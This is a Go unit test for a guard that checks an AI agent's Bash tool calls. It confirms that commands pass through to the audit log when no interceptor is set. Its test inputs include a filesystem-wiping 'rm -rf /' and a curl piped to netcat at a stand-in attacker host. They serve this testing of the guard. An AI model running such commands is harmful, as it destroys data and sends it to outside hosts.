package guard

import (
	"context"
	"encoding/json"
	"testing"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		v := g.PreToolUse(context.Background(), "Bash", input)
		if v.Action == "deny" || v.Action == "ask" {
			t.Errorf("without an interceptor no command should be blocked, got %q for %q", v.Action, cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}
